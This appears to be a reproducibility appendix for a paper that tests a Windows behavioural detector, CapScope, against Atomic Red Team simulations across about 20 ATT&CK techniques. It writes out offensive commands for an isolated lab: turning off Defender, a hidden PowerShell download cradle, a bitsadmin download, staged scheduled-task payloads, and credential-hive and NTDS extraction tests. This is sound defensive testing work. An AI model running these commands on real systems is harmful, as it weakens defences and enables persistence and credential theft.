# Atomic Red Team and Manual Attack Simulation

This document lists the Atomic Red Team atomics and manual attack simulations used
in the paper's ART evaluation (Section 4, `Atomic Red Team and Manual Attack Simulation`).
The paper reports results on 30 binaries spanning 20 MITRE ATT&CK techniques across
seven tactics: 1 reached ConfirmedAttackChain, 21 reached OutOfBound, 8 held at
Suspicious, 0 were missed.

Tests were executed with [`invoke-atomicredteam`](https://github.com/redcanaryco/invoke-atomicredteam)
on an air-gapped Windows 11 VM with CapScope running in `--detect` mode. Where an
Atomic test requires network fetch that is not reachable in the isolated lab, an
equivalent offline command is provided. CapScope verdicts depend on behavioral
signals observed at runtime, not on whether the network fetch succeeds; the
invocation pattern and resulting child behavior are what drive detection.

## Installation on the air-gapped VM

Standard procedure. Download the Atomic Red Team library
(`atomic-red-team-master.zip`) and the `invoke-atomicredteam` framework on a host
with internet access, transfer both to the VM, and extract.

```powershell
New-Item -ItemType Directory -Path "C:\AtomicRedTeam\atomics" -Force
Expand-Archive -Path "<path>\atomic-red-team-master.zip" -DestinationPath "C:\Temp\ART" -Force
Copy-Item -Path "C:\Temp\ART\atomic-red-team-master\atomics\*" -Destination "C:\AtomicRedTeam\atomics" -Recurse -Force
Expand-Archive -Path "<path>\invoke-atomicredteam-master.zip" -DestinationPath "C:\AtomicRedTeam\invoke" -Force
Import-Module "C:\AtomicRedTeam\invoke\invoke-atomicredteam-master\Invoke-AtomicRedTeam.psd1" -Force
$PSDefaultParameterValues = @{"Invoke-AtomicTest:PathToAtomicsFolder" = "C:\AtomicRedTeam\atomics"}
```

If `Import-Module` fails with an execution policy error:

```powershell
Set-ExecutionPolicy Bypass -Scope Process -Force
```

Windows Defender must be disabled on the target VM; otherwise it will quarantine
test payloads before CapScope observes them.

```powershell
Set-MpPreference -DisableRealtimeMonitoring $true
Set-MpPreference -DisableBehaviorMonitoring $true
Set-MpPreference -DisableIOAVProtection $true
Set-MpPreference -DisableScriptScanning $true
```

## Running a test

For each entry below, run:

```powershell
Invoke-AtomicTest TXXXX -TestNumbers N -CheckPrereqs
Invoke-AtomicTest TXXXX -TestNumbers N
Invoke-AtomicTest TXXXX -TestNumbers N -Cleanup
```

Wait a few seconds between tests for CapScope to emit the verdict. Inspect
`C:\CapScope\logs\capscope_detect_*.jsonl` for the `VERDICT` record naming the
binary and the rule that fired.

---

## Tests reaching ConfirmedAttackChain (1)

### netsh.exe — T1562.004 (firewall disable from non-enterprise parent)

```powershell
Invoke-AtomicTest T1562.004 -TestNumbers 1 -CheckPrereqs
Invoke-AtomicTest T1562.004 -TestNumbers 1
Invoke-AtomicTest T1562.004 -TestNumbers 1 -Cleanup
```

Expected verdict: **ConfirmedAttackChain** via the firewall-disable-from-non-enterprise-parent condition.

---

## Tests reaching OutOfBound (21)

### certutil.exe — T1140 (decode) + T1105 (download)

```powershell
Invoke-AtomicTest T1140 -TestNumbers 1 -CheckPrereqs
Invoke-AtomicTest T1140 -TestNumbers 1
Invoke-AtomicTest T1140 -TestNumbers 1 -Cleanup
```

Offline encode-and-decode that produces executable output:

```powershell
certutil -encode C:\Windows\System32\calc.exe C:\Users\Public\encoded.txt
certutil -decode C:\Users\Public\encoded.txt C:\Users\Public\decoded.exe
Remove-Item C:\Users\Public\encoded.txt, C:\Users\Public\decoded.exe
```

Expected: OutOfBound via external retrieval converging with executable output.

### bitsadmin.exe — T1197 (BITS persistence) + T1105

```powershell
Invoke-AtomicTest T1197 -TestNumbers 1 -CheckPrereqs
Invoke-AtomicTest T1197 -TestNumbers 1
Invoke-AtomicTest T1197 -TestNumbers 1 -Cleanup
```

Offline equivalent for transfer-to-staging with exec output:

```powershell
bitsadmin /transfer myJob /download /priority HIGH http://localhost/test.exe C:\Users\Public\test.exe
```

Expected: OutOfBound via staging-path transfer converging with executable output.

### regsvr32.exe — T1218.010 (Squiblydoo scrobj)

```powershell
Invoke-AtomicTest T1218.010 -TestNumbers 1 -CheckPrereqs
Invoke-AtomicTest T1218.010 -TestNumbers 1
Invoke-AtomicTest T1218.010 -TestNumbers 1 -Cleanup
```

Expected: OutOfBound via zero-ambiguity `scrobj.dll` condition.

### rundll32.exe — T1218.011 (script protocol handler)

```powershell
Invoke-AtomicTest T1218.011 -TestNumbers 1 -CheckPrereqs
Invoke-AtomicTest T1218.011 -TestNumbers 1
Invoke-AtomicTest T1218.011 -TestNumbers 1 -Cleanup
```

Expected: OutOfBound via zero-ambiguity `javascript:` protocol condition.

User-path DLL convergence test (offline):

```powershell
Copy-Item C:\Windows\System32\amsi.dll C:\Users\Public\Downloads\test.dll
rundll32.exe C:\Users\Public\Downloads\test.dll,DllCanUnloadNow
Remove-Item C:\Users\Public\Downloads\test.dll
```

Expected: OutOfBound via user-path DLL converging with LOLBin child.

### msiexec.exe — T1218.007

```powershell
Invoke-AtomicTest T1218.007 -TestNumbers 1 -CheckPrereqs
Invoke-AtomicTest T1218.007 -TestNumbers 1
Invoke-AtomicTest T1218.007 -TestNumbers 1 -Cleanup
```

Expected: OutOfBound via DLL proxy-load from staging path.

### cmd.exe — T1564.004 (ADS write), T1059.003

ADS write (offline):

```powershell
cmd.exe /c "echo test_payload > C:\Users\Public\test.txt:hidden.bat"
Remove-Item C:\Users\Public\test.txt
```

Expected: OutOfBound via ADS write signal converging with executable payload path.

### wscript.exe — T1059.005 (staging script spawning LOLBin)

```powershell
'CreateObject("WScript.Shell").Run "cmd /c whoami"' | Out-File C:\Users\Public\Downloads\spawn.vbs
wscript.exe C:\Users\Public\Downloads\spawn.vbs
Remove-Item C:\Users\Public\Downloads\spawn.vbs
```

Expected: OutOfBound via staging-path script converging with LOLBin child spawn.

### schtasks.exe — T1053.005 (LOLBin task target)

```powershell
schtasks /create /tn "CapScopeTest" /tr "C:\Users\Public\Downloads\payload.exe" /sc once /st 23:59
schtasks /delete /tn "CapScopeTest" /f
```

Expected: OutOfBound via staging-path task target from non-enterprise parent.

### reg.exe — T1547.001 (Run-key persistence) + T1003.002 (credential hive)

```powershell
Invoke-AtomicTest T1547.001 -TestNumbers 1 -CheckPrereqs
Invoke-AtomicTest T1547.001 -TestNumbers 1
Invoke-AtomicTest T1547.001 -TestNumbers 1 -Cleanup
```

Expected: OutOfBound via Run-key persistence write from non-enterprise parent.

```powershell
Invoke-AtomicTest T1003.002 -TestNumbers 1 -CheckPrereqs
Invoke-AtomicTest T1003.002 -TestNumbers 1
Invoke-AtomicTest T1003.002 -TestNumbers 1 -Cleanup
```

Expected: OutOfBound via credential hive save.

### net.exe — T1136.001 (create user)

```powershell
Invoke-AtomicTest T1136.001 -TestNumbers 1 -CheckPrereqs
Invoke-AtomicTest T1136.001 -TestNumbers 1
Invoke-AtomicTest T1136.001 -TestNumbers 1 -Cleanup
```

Expected: OutOfBound via user-create converging with local-admin group addition.

### at.exe — T1053.002

```powershell
at 23:59 cmd.exe /c whoami
```

Expected: OutOfBound via LOLBin task payload.

### vssadmin.exe — T1490 (shadow copy deletion)

```powershell
Invoke-AtomicTest T1490 -TestNumbers 1 -CheckPrereqs
Invoke-AtomicTest T1490 -TestNumbers 1
Invoke-AtomicTest T1490 -TestNumbers 1 -Cleanup
```

Expected: OutOfBound via zero-ambiguity shadow-copy delete condition.

### bcdedit.exe — T1490 (recovery disable)

```powershell
Invoke-AtomicTest T1490 -TestNumbers 4 -CheckPrereqs
Invoke-AtomicTest T1490 -TestNumbers 4
Invoke-AtomicTest T1490 -TestNumbers 4 -Cleanup
```

Expected: OutOfBound via recovery-disable condition.

### wmic.exe — T1047 (process-call to LOLBin)

```powershell
wmic process call create "powershell.exe -c Get-Process"
```

Expected: OutOfBound via process-call-create targeting a LOLBin.

### esentutl.exe — T1003.003 (NTDS extraction)

```powershell
Invoke-AtomicTest T1003.003 -TestNumbers 3 -CheckPrereqs
Invoke-AtomicTest T1003.003 -TestNumbers 3
Invoke-AtomicTest T1003.003 -TestNumbers 3 -Cleanup
```

Expected: OutOfBound via credential-file copy.

### diskshadow.exe — T1218

```powershell
Invoke-AtomicTest T1218 -TestNumbers 1 -CheckPrereqs
Invoke-AtomicTest T1218 -TestNumbers 1
Invoke-AtomicTest T1218 -TestNumbers 1 -Cleanup
```

Expected: OutOfBound via script-mode invocation.

### eventvwr.exe — T1548.002 (UAC bypass)

```powershell
Invoke-AtomicTest T1548.002 -TestNumbers 1 -CheckPrereqs
Invoke-AtomicTest T1548.002 -TestNumbers 1
Invoke-AtomicTest T1548.002 -TestNumbers 1 -Cleanup
```

Expected: OutOfBound via UAC-bypass registry pattern.

### powershell.exe — T1059.001 (download cradle + encoded)

```powershell
powershell -nop -w hidden -noni -c "IEX(New-Object Net.WebClient).DownloadString('http://localhost/test')"
```

Expected: OutOfBound via download-cradle command pattern converging with stealth flags.

### msbuild.exe — T1127.001 (inline task)

```powershell
Invoke-AtomicTest T1127.001 -TestNumbers 1 -CheckPrereqs
Invoke-AtomicTest T1127.001 -TestNumbers 1
Invoke-AtomicTest T1127.001 -TestNumbers 1 -Cleanup
```

Expected: OutOfBound via inline-task execution.

### csc.exe — compile from non-build parent

```powershell
'public class Test { public static void Main() { System.Console.WriteLine("test"); } }' | Out-File C:\Users\Public\Downloads\test.cs
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe /out:C:\Users\Public\Downloads\test.exe C:\Users\Public\Downloads\test.cs
Remove-Item C:\Users\Public\Downloads\test.cs, C:\Users\Public\Downloads\test.exe
```

Expected: OutOfBound via non-build parent converging with executable output.

### vbc.exe — compile from non-build parent

```powershell
'Module Test : Sub Main() : System.Console.WriteLine("test") : End Sub : End Module' | Out-File C:\Users\Public\Downloads\test.vb
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\vbc.exe /out:C:\Users\Public\Downloads\test.exe C:\Users\Public\Downloads\test.vb
Remove-Item C:\Users\Public\Downloads\test.vb, C:\Users\Public\Downloads\test.exe
```

Expected: OutOfBound via non-build parent converging with executable output.

### forfiles.exe — T1202 (LOLBin proxy chain)

```powershell
forfiles /P C:\Windows\System32 /M cmd.exe /C "cmd /c whoami"
```

Expected: OutOfBound via indirect LOLBin invocation converging with a LOLBin child.

---

## Tests holding at Suspicious (8)

These tests produce a single ambiguous signal that does not reach the convergence
or zero-ambiguity threshold. Paper Table 4 documents the signal that fired and the
missing condition for each.

### mshta.exe — T1218.005 (inline VBScript, no LOLBin child)

```powershell
Invoke-AtomicTest T1218.005 -TestNumbers 3 -CheckPrereqs
Invoke-AtomicTest T1218.005 -TestNumbers 3
Invoke-AtomicTest T1218.005 -TestNumbers 3 -Cleanup
```

Signal fired: inline VBScript execution. Missing for enforcement: LOLBin child spawn.

### cscript.exe — T1059.005 (staging script, no LOLBin child)

```powershell
'WScript.Echo "test"' | Out-File C:\Users\Public\Downloads\test.vbs
cscript.exe C:\Users\Public\Downloads\test.vbs
Remove-Item C:\Users\Public\Downloads\test.vbs
```

Signal fired: staging-path script execution. Missing: LOLBin child spawn.

### cmstp.exe — T1218.003 (INF without UAC-bypass flags)

```powershell
Invoke-AtomicTest T1218.003 -TestNumbers 1 -CheckPrereqs
Invoke-AtomicTest T1218.003 -TestNumbers 1
Invoke-AtomicTest T1218.003 -TestNumbers 1 -Cleanup
```

Signal fired: INF-based execution. Missing: UAC bypass flags (`/s /au`).

### control.exe — T1218.002 (user-path CPL without child)

```powershell
Invoke-AtomicTest T1218.002 -TestNumbers 1 -CheckPrereqs
Invoke-AtomicTest T1218.002 -TestNumbers 1
Invoke-AtomicTest T1218.002 -TestNumbers 1 -Cleanup
```

Signal fired: user-path CPL load. Missing: LOLBin child spawn.

### odbcconf.exe — T1218.008 (DLL registration without REGSVR on staged DLL)

```powershell
Invoke-AtomicTest T1218.008 -TestNumbers 1 -CheckPrereqs
Invoke-AtomicTest T1218.008 -TestNumbers 1
Invoke-AtomicTest T1218.008 -TestNumbers 1 -Cleanup
```

Signal fired: DLL registration. Missing: `REGSVR` action on staged DLL.

### sc.exe — T1489 (service stop without convergent disable or config change)

```powershell
net stop WSearch
net start WSearch
```

Signal fired: security-service stop. Missing: convergent service disable or configuration change.

### regasm.exe — T1218.009 (staging assembly without executable output)

```powershell
Invoke-AtomicTest T1218.009 -TestNumbers 1 -CheckPrereqs
Invoke-AtomicTest T1218.009 -TestNumbers 1
Invoke-AtomicTest T1218.009 -TestNumbers 1 -Cleanup
```

Signal fired: staging-path assembly registration. Missing: executable output.

### regsvcs.exe — T1218.009 (staging assembly without non-build parent convergence)

```powershell
Invoke-AtomicTest T1218.009 -TestNumbers 2 -CheckPrereqs
Invoke-AtomicTest T1218.009 -TestNumbers 2
Invoke-AtomicTest T1218.009 -TestNumbers 2 -Cleanup
```

Signal fired: staging-path assembly registration. Missing: non-build parent convergence.

---

## Notes on offline execution

A subset of Atomic tests performs a network fetch during `-GetPrereqs` to pull
payload fixtures from GitHub. On an isolated VM these fetches will fail. The
offline commands provided above trigger the same behavioral signals CapScope
evaluates: path classification, child process creation, registry writes, file
output type classification, and command-line indicators. CapScope's verdicts do
not depend on whether an outbound connection succeeds, only on what the process
does locally at the OS level.

For tests where the official Atomic fixture is essential (for example, a specific
DLL provided by the atomic), copy the payload into
`C:\AtomicRedTeam\atomics\TXXXX\bin\` from the downloaded archive before running.

## Recording outcomes

Inspect CapScope's JSONL log after each test. The relevant fields for a verdict
event:

```
EventTime       : 2026-04-12T15:23:10.013Z
Level           : VERDICT
ProcessId       : 3476
ImageName       : netsh.exe
RuleId          : NS-CAC1
VerdictLevel    : ConfirmedAttackChain
Reason          : Firewall disabled by non-enterprise
```

Match `RuleId` and `VerdictLevel` against the expected outcome for each test.
